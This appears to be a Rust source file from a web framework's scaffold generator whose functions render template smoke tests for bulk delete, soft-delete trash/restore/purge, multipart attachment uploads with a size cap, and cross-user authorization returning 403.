    // the generated list's checkboxes do (`ids=1&ids=2`). One POST removes both
    // and redirects (303) to the index.
    for name in ["bulk-one", "bulk-two"] {
        client
            .post("/__PLURAL__")
            .form(&format!("name={name}&witness=w"))
            .send()
            .await
            .assert_status(303);
    }
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_body_contains("2 row(s)");
    client
        .post("/__PLURAL__/bulk_delete")
        .form("ids=1&ids=2")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_body_contains("0 row(s)");

    // An empty selection is a 303 no-op, NOT a 400: nothing was checked, so
    // nothing is deleted and the visitor lands back on the list.
    client
        .post("/__PLURAL__/bulk_delete")
        .form("")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_body_contains("0 row(s)");"#;
    TEMPLATE
        .replace(
            "__BULK_HANDLER__",
            if bulk_delete { BULK_HANDLER } else { "" },
        )
        .replace(
            "__BULK_ROUTE__",
            if bulk_delete { ", bulk_delete" } else { "" },
        )
        .replace("__BULK_STEPS__", if bulk_delete { BULK_STEPS } else { "" })
        .replace("__PASCAL__", pascal_name)
        .replace("__PLURAL__", plural)
}

/// Render the trash / restore / purge lifecycle smoke test (issue #1332, AC7).
///
/// Emitted alongside [`render_write_path_smoke_test`] for every `--soft-delete`
/// scaffold that gets the trash surface, and follows the same #1127 in-process
/// style: a process-local stand-in for the persistence layer, so it runs green
/// without Docker (unlike the `TestDb`-backed index smoke test, which is
/// `#[ignore]`d).
///
/// The stand-in's `deleted` flag plays the part of the `deleted_at` column
/// `--soft-delete` adds, and each handler mirrors its generated counterpart's
/// contract: the index hides trashed rows, the trash page shows only those,
/// restore/purge refuse a row that is not in the trash (the generated handlers'
/// `deleted_at IS NOT NULL` guard load), and every write redirects with 303.
#[allow(clippy::too_many_lines)] // the emitted test body is one raw-string template
pub(super) fn render_trash_lifecycle_smoke_test(pascal_name: &str, plural: &str) -> String {
    const TEMPLATE: &str = r#"
// ── trash / restore / purge lifecycle (issue #1332) ───────────────────────
//
// The full recover-from-trash flow in one in-process test against a stand-in
// resource: create -> delete (soft) -> present in Trash and absent from the
// index -> restore -> back in the index and out of Trash -> purge -> gone from
// both. `TestApp::new()` disables CSRF, so these same-origin form POSTs need no
// `_csrf` token (the generated trash view injects one for the browser).
//
// The handlers are stand-ins, not the generated `routes::__PLURAL__` ones: a
// `tests/` binary cannot import a project's own code when the project has no
// `src/lib.rs` (see `docs/guide/tutorial/11-testing.md`).
#[tokio::test]
async fn __PLURAL___trash_restore_purge_lifecycle() {
    use autumn_web::test::{TestApp, TestClient};

    // `(id, title, deleted)` rows shared across requests within this test. The
    // `deleted` flag stands in for the `deleted_at` timestamp column.
    static TRASH_STORE: std::sync::Mutex<Vec<(i64, String, bool)>> =
        std::sync::Mutex::new(Vec::new());

    // The index hides trashed rows, exactly as the soft-delete repository's
    // `deleted_at IS NULL` filter does for the generated `index`.
    #[get("/__PLURAL__")]
    async fn index() -> Markup {
        let store = TRASH_STORE.lock().unwrap();
        let live: Vec<&(i64, String, bool)> = store.iter().filter(|row| !row.2).collect();
        html! {
            h1 { "__PASCAL__s" }
            p { (live.len()) " row(s)" }
            ul { @for row in &live { li { (row.1.as_str()) } } }
        }
    }

    // The trash page is the mirror image: only the rows the delete button
    // marked deleted, which is what `only_deleted` returns.
    #[get("/__PLURAL__/trash")]
    async fn trash() -> Markup {
        let store = TRASH_STORE.lock().unwrap();
        let deleted: Vec<&(i64, String, bool)> = store.iter().filter(|row| row.2).collect();
        html! {
            h1 { "__PASCAL__ trash" }
            p { (deleted.len()) " trashed" }
            ul { @for row in &deleted { li { (row.1.as_str()) } } }
        }
    }

    #[post("/__PLURAL__")]
    async fn create(body: autumn_web::reexports::axum::body::Bytes) -> impl IntoResponse {
        let title = autumn_web::form::field_from_urlencoded(&body, "title").unwrap_or_default();
        let mut store = TRASH_STORE.lock().unwrap();
        let id = store.iter().map(|row| row.0).max().unwrap_or(0) + 1;
        store.push((id, title, false));
        Redirect::to("/__PLURAL__")
    }

    // Soft delete: mark the row instead of dropping it, matching the generated
    // `destroy` under `--soft-delete`.
    #[post("/__PLURAL__/{id}/delete")]
    async fn destroy(id: Path<i64>) -> impl IntoResponse {
        let mut store = TRASH_STORE.lock().unwrap();
        for row in store.iter_mut().filter(|row| row.0 == *id) {
            row.2 = true;
        }
        Redirect::to("/__PLURAL__")
    }

    #[post("/__PLURAL__/{id}/restore")]
    async fn restore(id: Path<i64>) -> impl IntoResponse {
        let mut store = TRASH_STORE.lock().unwrap();
        // The generated handler loads its row with `deleted_at IS NOT NULL`, so
        // a row that is not in the trash cannot be restored from it.
        let Some(row) = store.iter_mut().find(|row| row.0 == *id && row.2) else {
            return StatusCode::NOT_FOUND.into_response();
        };
        row.2 = false;
        Redirect::to("/__PLURAL__/trash").into_response()
    }

    #[post("/__PLURAL__/{id}/purge")]
    async fn purge(id: Path<i64>) -> impl IntoResponse {
        let mut store = TRASH_STORE.lock().unwrap();
        // Same guard: purge is the only hard delete, and it must never reach a
        // row that was not soft-deleted first.
        if !store.iter().any(|row| row.0 == *id && row.2) {
            return StatusCode::NOT_FOUND.into_response();
        }
        store.retain(|row| row.0 != *id);
        Redirect::to("/__PLURAL__/trash").into_response()
    }

    let client: TestClient = TestApp::new()
        .routes(routes![index, trash, create, destroy, restore, purge])
        .build();

    // Create: the row is live and listed on the index.
    client
        .post("/__PLURAL__")
        .form("title=recoverable")
        .send()
        .await
        .assert_status(303);
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("recoverable")
        .assert_body_contains("1 row(s)");

    // Delete (soft): the row leaves the index and turns up in the trash.
    client
        .post("/__PLURAL__/1/delete")
        .send()
        .await
        .assert_status(303);
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("0 row(s)");
    client
        .get("/__PLURAL__/trash")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("recoverable")
        .assert_body_contains("1 trashed");

    // Restore: back in the index, gone from the trash.
    client
        .post("/__PLURAL__/1/restore")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__/trash");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("recoverable")
        .assert_body_contains("1 row(s)");
    client
        .get("/__PLURAL__/trash")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("0 trashed");

    // A live row is not in the trash, so neither recovery action can touch it.
    client
        .post("/__PLURAL__/1/restore")
        .send()
        .await
        .assert_status(404);
    client
        .post("/__PLURAL__/1/purge")
        .send()
        .await
        .assert_status(404);
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_body_contains("1 row(s)");

    // Purge: soft-delete first, then permanently remove — gone from both views.
    client
        .post("/__PLURAL__/1/delete")
        .send()
        .await
        .assert_status(303);
    client
        .post("/__PLURAL__/1/purge")
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__/trash");
    client
        .get("/__PLURAL__/trash")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("0 trashed");
    client
        .get("/__PLURAL__")
        .send()
        .await
        .assert_ok()
        .assert_body_contains("0 row(s)");
}
"#;
    TEMPLATE
        .replace("__PASCAL__", pascal_name)
        .replace("__PLURAL__", plural)
}

/// Render the multipart attachment write-path smoke test (issue #1236, AC6).
///
/// Emitted alongside [`render_write_path_smoke_test`] whenever a scaffold has at
/// least one attachment field, and follows the same #1127 in-process style: a
/// process-local stand-in for the persistence layer, no database required, so it
/// runs green without Docker (unlike the `TestDb`-backed index/api smoke tests,
/// which are `#[ignore]`d). It drives a zero-JS `multipart/form-data` create
/// through the real `Multipart` extractor and
/// the real `save_to_blob_store` against a real
/// [`LocalBlobStore`](autumn_web::storage::LocalBlobStore), binds the returned
/// `Blob` on the record, then asserts the persisted record's attachment column
/// holds a non-empty blob key — the AC's literal requirement ("the blob key is
/// bound") — AND that the uploaded bytes actually landed in the store at that
/// key. The handler is an in-test stand-in (a `tests/` binary cannot import the
/// project's own routes) that runs the SAME blob path the generated `create`
/// handler runs.
#[allow(clippy::too_many_lines)] // the emitted test body is one raw-string template
pub(super) fn render_attachment_multipart_write_path_smoke_test(
    pascal_name: &str,
    plural: &str,
    fields: &[Field],
) -> String {
    const TEMPLATE: &str = r#"

// ── multipart attachment write-path (issue #1236) ──────────────────────────
//
// Follows the #1127 in-process write-path style (a process-local stand-in for
// the persistence layer, no database required, so these run without Docker):
// a zero-JS `multipart/form-data` create drives the REAL `Multipart` extractor
// and the REAL `save_to_blob_store` against a REAL `LocalBlobStore`. The
// handlers are in-test stand-ins (a `tests/` binary cannot import the
// project's own routes) running the SAME blob path the generated `create`
// handler runs. `TestApp::new()` disables CSRF, so the hand-built bodies carry
// no `_csrf` part (the real form injects one as its first field).

/// A real on-disk blob store for the probes below, plus its root directory so
/// the caller can remove it when the test finishes.
fn __PLURAL___probe_blob_store()
-> (std::sync::Arc<autumn_web::storage::LocalBlobStore>, std::path::PathBuf) {
    use autumn_web::storage::LocalBlobStore;
    use autumn_web::storage::local::SigningKey;

    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or_default();
    let root = std::env::temp_dir().join(format!("__PLURAL__-blob-probe-{nanos}"));
    let store = std::sync::Arc::new(
        LocalBlobStore::new(
            "test",
            root.clone(),
            "/_blobs",
            std::time::Duration::from_secs(60),
            SigningKey::new(b"test-signing-key".to_vec()),
            Vec::new(),
        )
        .expect("build local blob store"),
    );
    (store, root)
}

/// A `multipart/form-data` body (boundary `BOUND`) with one text part for a
/// sibling column and, when `file` is `Some`, one file part for the attachment
/// column — exactly what a browser submits from the scaffolded form.
fn __PLURAL___probe_body(file: Option<&str>) -> String {
    let mut body = String::from(
        "--BOUND\r\nContent-Disposition: form-data; name=\"__TEXT_FIELD__\"\r\n\r\nhello\r\n",
    );
    if let Some(contents) = file {
        body.push_str(
            "--BOUND\r\nContent-Disposition: form-data; \
             name=\"__ATTACH__\"; filename=\"upload.png\"\r\n\
             Content-Type: image/png\r\n\r\n",
        );
        body.push_str(contents);
        body.push_str("\r\n");
    }
    body.push_str("--BOUND--\r\n");
    body
}

/// A multipart create stores the file and binds its `Blob` on the record, and
/// the uploaded bytes really do land in the store at the bound key.
#[tokio::test]
async fn __PLURAL___multipart_upload_binds_blob_key() {
    use autumn_web::storage::{BlobStore, BlobStoreState};

    // Process-local stand-in for the persistence layer: the attachment `Blob`
    // bound on each created record (mirrors the `New__PASCAL__.__ATTACH__`
    // column the generated `create` handler sets). No database required.
    static STORE: std::sync::Mutex<Vec<autumn_web::storage::Blob>> =
        std::sync::Mutex::new(Vec::new());

    #[post("/__PLURAL__/upload-probe")]
    async fn create(
        autumn_web::extract::State(state): autumn_web::extract::State<autumn_web::AppState>,
        mut multipart: autumn_web::extract::Multipart,
    ) -> AutumnResult<Redirect> {
        let store = state
            .extension::<BlobStoreState>()
            .expect("blob store configured")
            .store()
            .clone();
        while let Some(field) = multipart.next_field().await? {
            if field.name() == Some("__ATTACH__")
                && field.file_name().is_some_and(|name| !name.is_empty())
            {
                let nanos = std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| d.as_nanos())
                    .unwrap_or_default();
                let key = format!("__PLURAL__/__ATTACH__/{nanos}");
                let blob = field.save_to_blob_store(&*store, key).await?;
                STORE.lock().unwrap().push(blob);
            }
        }
        Ok(Redirect::to("/__PLURAL__"))
    }

    let (blob_store, blob_root) = __PLURAL___probe_blob_store();
    let store_handle = blob_store.clone();

    let client: TestClient = TestApp::new()
        .routes(routes![create])
        .state_initializer(move |state| {
            state.insert_extension(BlobStoreState::new(blob_store.clone()));
        })
        .build();

    // The multipart create succeeds and redirects (303), exactly like the real
    // generated attachment handler.
    client
        .post("/__PLURAL__/upload-probe")
        .header("content-type", "multipart/form-data; boundary=BOUND")
        .body(__PLURAL___probe_body(Some("not-an-empty-file")))
        .send()
        .await
        .assert_status(303)
        .assert_header("location", "/__PLURAL__");

    // The persisted record bound a non-empty blob key with the expected prefix.
    let bound = STORE
        .lock()
        .unwrap()
        .last()
        .cloned()
        .expect("a record was created with an attachment blob");
    assert!(
        !bound.key.is_empty(),
        "the attachment column must bind a non-empty blob key"
    );
    assert!(
        bound.key.starts_with("__PLURAL__/__ATTACH__/"),
        "bound key: {}",
        bound.key
    );

    // The uploaded bytes actually landed in the store at the bound key.
    let stored_bytes = store_handle
        .get(&bound.key)
        .await
        .expect("blob present in store at the bound key");
    assert_eq!(&stored_bytes[..], b"not-an-empty-file");

    let _ = std::fs::remove_dir_all(&blob_root);
}

/// An upload over `security.upload.max_file_size_bytes` is rejected with `413`
/// and nothing is left behind in the store. The cap is driven through the real
/// config knob, not a per-route override, so this also proves the scaffolded
/// handler honours whatever the app configures.
#[tokio::test]
async fn __PLURAL___multipart_upload_over_limit_is_413() {
    use autumn_web::storage::{BlobStore, BlobStoreState};

    #[post("/__PLURAL__/limit-probe")]
    async fn create(
        autumn_web::extract::State(state): autumn_web::extract::State<autumn_web::AppState>,
        mut multipart: autumn_web::extract::Multipart,
    ) -> AutumnResult<Redirect> {
        let store = state
            .extension::<BlobStoreState>()
            .expect("blob store configured")
            .store()
            .clone();
        while let Some(field) = multipart.next_field().await? {
            if field.name() == Some("__ATTACH__")
                && field.file_name().is_some_and(|name| !name.is_empty())
            {
                field
                    .save_to_blob_store(&*store, "__PLURAL__/__ATTACH__/over-limit")
                    .await?;
            }
        }
        Ok(Redirect::to("/__PLURAL__"))
    }

    let (blob_store, blob_root) = __PLURAL___probe_blob_store();
    let store_handle = blob_store.clone();

    // Same defaults `TestApp::new()` uses, with a deliberately tiny per-file cap.
    let mut config = autumn_web::config::AutumnConfig::default();
    config.profile = Some("test".into());
    config.security.csrf.enabled = false;
    config.security.upload.max_file_size_bytes = 16;

    let client: TestClient = TestApp::new()
        .config(config)
        .routes(routes![create])
        .state_initializer(move |state| {
            state.insert_extension(BlobStoreState::new(blob_store.clone()));
        })
        .build();

    client
        .post("/__PLURAL__/limit-probe")
        .header("content-type", "multipart/form-data; boundary=BOUND")
        .body(__PLURAL___probe_body(Some(&"x".repeat(4096))))
        .send()
        .await
        .assert_status(413);

    // Rejected part-way through, the store holds no object at the key: the
    // backend writes to a temp sibling and unlinks it when the cap trips, so
    // neither partial bytes nor a `.meta` sidecar survive. (The key's parent
    // directories are still created, so this asserts on the object, not the
    // directory tree.)
    let residue = store_handle
        .head("__PLURAL__/__ATTACH__/over-limit")
        .await
        .expect("head on a missing key reports absence, not an error");
    assert!(
        residue.is_none(),
        "a rejected oversized upload must leave no object behind: {residue:?}"
    );

    let _ = std::fs::remove_dir_all(&blob_root);
}

/// Submitting the form with no file selected succeeds and leaves the optional
/// attachment column NULL — the empty file input a browser sends must not be
/// mistaken for an upload.
#[tokio::test]
async fn __PLURAL___multipart_create_without_file_is_null() {
    use autumn_web::storage::BlobStoreState;

    static STORE: std::sync::Mutex<Vec<Option<autumn_web::storage::Blob>>> =
        std::sync::Mutex::new(Vec::new());

    #[post("/__PLURAL__/null-probe")]
    async fn create(
        autumn_web::extract::State(state): autumn_web::extract::State<autumn_web::AppState>,
        mut multipart: autumn_web::extract::Multipart,
    ) -> AutumnResult<Redirect> {
        let store = state
            .extension::<BlobStoreState>()
            .expect("blob store configured")
            .store()
            .clone();
        let mut __ATTACH___blob: Option<autumn_web::storage::Blob> = None;
        while let Some(field) = multipart.next_field().await? {
            if field.name() == Some("__ATTACH__")
                && field.file_name().is_some_and(|name| !name.is_empty())
            {
                __ATTACH___blob = Some(
                    field
                        .save_to_blob_store(&*store, "__PLURAL__/__ATTACH__/unused")
                        .await?,
                );
            }
        }
        // Mirrors `new.__ATTACH__ = __ATTACH___blob;` in the generated handler.
        STORE.lock().unwrap().push(__ATTACH___blob);
        Ok(Redirect::to("/__PLURAL__"))
    }

    let (blob_store, blob_root) = __PLURAL___probe_blob_store();

    let client: TestClient = TestApp::new()
        .routes(routes![create])
        .state_initializer(move |state| {
            state.insert_extension(BlobStoreState::new(blob_store.clone()));
        })
        .build();

    // A browser submitting the form with nothing chosen sends an empty file
    // part; assert the stricter case too by sending no file part at all.
    for body in [
        __PLURAL___probe_body(None),
        "--BOUND\r\nContent-Disposition: form-data; \
         name=\"__ATTACH__\"; filename=\"\"\r\n\r\n\r\n--BOUND--\r\n"
            .to_owned(),
    ] {
        client
            .post("/__PLURAL__/null-probe")
            .header("content-type", "multipart/form-data; boundary=BOUND")
            .body(body)
            .send()
            .await
            .assert_status(303);

        let bound = STORE
            .lock()
            .unwrap()
            .last()
            .cloned()
            .expect("a record was created");
        assert!(
            bound.is_none(),
            "the optional attachment column must stay NULL when no file is submitted, got: {bound:?}"
        );
    }

    let _ = std::fs::remove_dir_all(&blob_root);
}
"#;
    let attach = fields
        .iter()
        .find(|f| f.kind.is_attachment())
        .map_or("attachment", |f| f.name.as_str());
    // A text part sent beside the file part; the stand-in handler ignores it.
    let text_field = fields
        .iter()
        .find(|f| !f.kind.is_attachment())
        .map_or("note", |f| f.name.as_str());
    TEMPLATE
        .replace("__PASCAL__", pascal_name)
        .replace("__PLURAL__", plural)
        .replace("__ATTACH__", attach)
        .replace("__TEXT_FIELD__", text_field)
}

/// Render the cross-user record-level-authorization smoke test (issue #1125,
/// AC4/AC6): with an owner column present, a user may only update/delete rows
/// they own. A stand-in resource seeded with a row owned by user A is exercised
/// while acting as user B — the mutating routes must be forbidden (403, via the
/// test-level `ForbiddenResponse::Forbidden403`
/// override so the demonstration asserts a concrete 403 rather than the app-wide
/// default hide-existence 404) and B's index must exclude A's rows. Then acting
/// as the owner (A), the same update succeeds. Self-contained (a process-local
/// store stands in for the database), so it runs in-process with no external
/// services, exactly like the write-path CRUD test above.
#[allow(clippy::too_many_lines)] // the emitted test body is one raw-string template
pub(super) fn render_cross_user_forbidden_smoke_test(plural: &str) -> String {
    const TEMPLATE: &str = r#"

// ── cross-user record-level authorization (issue #1125) ───────────────────
//
// Owner-or-admin update/delete. A row owned by user A is off-limits to user B:
// B's update/delete are forbidden (403) and B's index excludes A's rows, while
// the owner (A) is allowed. `TestApp::new()` disables CSRF; the 403 comes from
// the registered policy + the `ForbiddenResponse::Forbidden403` test override.
#[tokio::test]
async fn __PLURAL___cross_user_mutations_are_forbidden() {
    use autumn_web::authorization::{authorize, BoxFuture, Policy, PolicyContext};
    use autumn_web::test::{TestApp, TestClient};

    #[derive(Clone)]
    struct OwnedRow {
        id: i64,
        owner_id: i64,
    }

    // Process-local stand-in for the persistence layer.
    static STORE: std::sync::Mutex<Vec<OwnedRow>> = std::sync::Mutex::new(Vec::new());

    fn find_row(id: i64) -> Option<OwnedRow> {
        STORE.lock().unwrap().iter().find(|r| r.id == id).cloned()
    }

    #[derive(Default)]
    struct OwnedRowPolicy;

    impl Policy<OwnedRow> for OwnedRowPolicy {
        fn can_update<'a>(&'a self, ctx: &'a PolicyContext, row: &'a OwnedRow) -> BoxFuture<'a, bool> {
            Box::pin(async move { ctx.has_role("admin") || ctx.user_id_i64() == Some(row.owner_id) })
        }
        fn can_delete<'a>(&'a self, ctx: &'a PolicyContext, row: &'a OwnedRow) -> BoxFuture<'a, bool> {
            Box::pin(async move { ctx.has_role("admin") || ctx.user_id_i64() == Some(row.owner_id) })
        }
    }

    #[secured]
    #[get("/owned")]
    async fn index(
        autumn_web::extract::State(state): autumn_web::extract::State<autumn_web::AppState>,
        session: autumn_web::session::Session,
    ) -> autumn_web::AutumnResult<autumn_web::Markup> {
        let ctx = PolicyContext::from_request(&state, &session).await;
        let me = ctx.user_id_i64().unwrap_or(-1);
        let ids: Vec<i64> = STORE
            .lock()
            .unwrap()
            .iter()
            .filter(|r| r.owner_id == me)
            .map(|r| r.id)
            .collect();
        Ok(autumn_web::html! { @for id in &ids { p { "owned-row-" (id) } } })
    }

    #[secured]
    #[post("/owned/{id}/update")]
    async fn update(
        id: autumn_web::extract::Path<i64>,
        autumn_web::extract::State(state): autumn_web::extract::State<autumn_web::AppState>,
        session: autumn_web::session::Session,
    ) -> autumn_web::AutumnResult<autumn_web::Redirect> {
        let row = find_row(*id).ok_or_else(|| autumn_web::AutumnError::not_found_msg("not found"))?;
        authorize::<OwnedRow>(&state, &session, "update", &row).await?;
        Ok(autumn_web::Redirect::to("/owned"))
    }

    #[secured]
    #[post("/owned/{id}/delete")]
    async fn destroy(
        id: autumn_web::extract::Path<i64>,
        autumn_web::extract::State(state): autumn_web::extract::State<autumn_web::AppState>,
        session: autumn_web::session::Session,
    ) -> autumn_web::AutumnResult<autumn_web::Redirect> {
        let row = find_row(*id).ok_or_else(|| autumn_web::AutumnError::not_found_msg("not found"))?;
        authorize::<OwnedRow>(&state, &session, "delete", &row).await?;
        STORE.lock().unwrap().retain(|r| r.id != *id);
        Ok(autumn_web::Redirect::to("/owned"))
    }

    {
        let mut store = STORE.lock().unwrap();
        store.clear();
        // Row 1 is owned by user A (id 1).
        store.push(OwnedRow { id: 1, owner_id: 1 });
    }

    let client: TestClient = TestApp::new()
        .routes(routes![index, update, destroy])
        .policy::<OwnedRow, _>(OwnedRowPolicy::default())
        .forbidden_response(autumn_web::authorization::ForbiddenResponse::Forbidden403)
        .build();

    // Acting as user B (id 2), who owns nothing.
    client.acting_as(2).await;

    // B cannot update or delete A's row.
    client.post("/owned/1/update").send().await.assert_status(403);
    client.post("/owned/1/delete").send().await.assert_status(403);

    // B's index excludes A's rows.
    let body = client.get("/owned").send().await.assert_ok().text();
    assert!(!body.contains("owned-row-1"), "B must not see A's row: {body}");

    // The owner (A, id 1) is allowed to update their own row.
    client.acting_as(1).await;
    client.post("/owned/1/update").send().await.assert_status(303);
}
"#;
    TEMPLATE.replace("__PLURAL__", plural)
}
